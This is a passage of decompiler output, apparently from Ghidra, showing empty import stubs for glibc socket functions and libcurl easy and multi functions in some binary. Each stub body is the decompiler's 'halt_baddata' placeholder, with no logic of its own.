int socket(int __domain,int __type,int __protocol)

{
                    /* socket@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_easy_setopt @ 000310a0 ----
void curl_easy_setopt(void)

{
                    /* curl_easy_setopt@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_easy_cleanup @ 000310a8 ----
void curl_easy_cleanup(void)

{
                    /* curl_easy_cleanup@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_slist_append @ 000310ac ----
void curl_slist_append(void)

{
                    /* curl_slist_append@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_easy_init @ 000310b4 ----
void curl_easy_init(void)

{
                    /* curl_easy_init@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- connect @ 000310c4 ----
int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* connect@GLIBC_2.4 */
  halt_baddata();
}

// ---- curl_multi_setopt @ 000310d8 ----
void curl_multi_setopt(void)

{
                    /* curl_multi_setopt@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_multi_init @ 000310dc ----
void curl_multi_init(void)

{
                    /* curl_multi_init@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_multi_cleanup @ 000310e4 ----
void curl_multi_cleanup(void)

{
                    /* curl_multi_cleanup@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- curl_multi_info_read @ 000310f4 ----
void curl_multi_info_read(void)

{
                    /* curl_multi_info_read@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- _ITM_deregisterTMCloneTable @ 00031100 ----
void _ITM_deregisterTMCloneTable(void)

{
  halt_baddata();
}

// ---- curl_multi_add_handle @ 0003110c ----
void curl_multi_add_handle(void)

{
                    /* curl_multi_add_handle@CURL_OPENSSL_4 */
  halt_baddata();
}

// ---- _ITM_registerTMCloneTable @ 00031118 ----
void _ITM_registerTMCloneTable(void)

{
  halt_baddata();
}

// ---- __isoc23_strtol @ 0003112c ----
void __isoc23_strtol(void)

{
                    /* __isoc23_strtol@GLIBC_2.38 */
  halt_baddata();
}
